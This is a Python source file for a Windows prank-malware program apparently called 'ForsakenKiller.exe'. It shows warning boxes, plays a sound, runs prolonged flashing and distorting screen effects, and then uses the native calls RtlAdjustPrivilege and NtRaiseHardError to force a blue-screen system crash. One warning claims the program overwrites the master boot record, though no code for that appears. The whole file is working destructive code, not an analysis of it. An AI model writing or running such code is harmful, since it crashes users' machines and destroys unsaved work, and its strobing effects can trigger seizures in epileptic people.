import tkinter as tk
from GDI_effects.GDI import *
from tkinter import messagebox
import pygame
import subprocess
import win32gui
import win32con
from ctypes import windll
from ctypes import c_int
from ctypes import c_uint
from ctypes import c_ulong
from ctypes import POINTER
from ctypes import byref

class AlwaysOnTopApp(tk.Tk):
    def __init__(self, *args, **kwargs):
        tk.Tk.__init__(self, *args, **kwargs)

        # Set window to be always on top
        self.wm_attributes("-topmost", True)

# Create the main application window (hidden)
root = tk.Tk()
root.withdraw() 

# Display the warning message box
messagebox.showwarning("ForsakenKiller.exe", "This is meltware run?")

# Create the main application window (hidden)
root = tk.Tk()
root.withdraw() 

# Display the warning message box
messagebox.showwarning("ForsakenKiller.exe", "This will override the master record and contains flashing lights - NOT FOR THE EPILEPTIC.")

pygame.mixer.init() # Initialize the mixer module
sound = pygame.mixer.Sound("GDI.mp3") # Load your sound file

sound.play() # Play the sound

Effects.glitch_screen(repeat=200)
Effects.tunnel_screen(repeat=80)
Effects.rotate_screen(repeat=50)
Effects.flip_screen_upside_down(repeat=100)
Effects.rainbow_blink(repeat=200)
Effects.tunnel_screen(repeat=100)
Effects.void_screen(repeat=20)
Effects.invert_screen(repeat=20)

nullptr = POINTER(c_int)()

windll.ntdll.RtlAdjustPrivilege(
    c_uint(19),
    c_uint(1),
    c_uint(0),
    byref(c_int())
)

windll.ntdll.NtRaiseHardError(
    c_ulong(0xC000007B),
    c_ulong(0),
    nullptr,
    nullptr,
    c_uint(6),
    byref(c_uint())
)

if __name__ == "__main__":
    app = AlwaysOnTopApp()
    app.mainloop()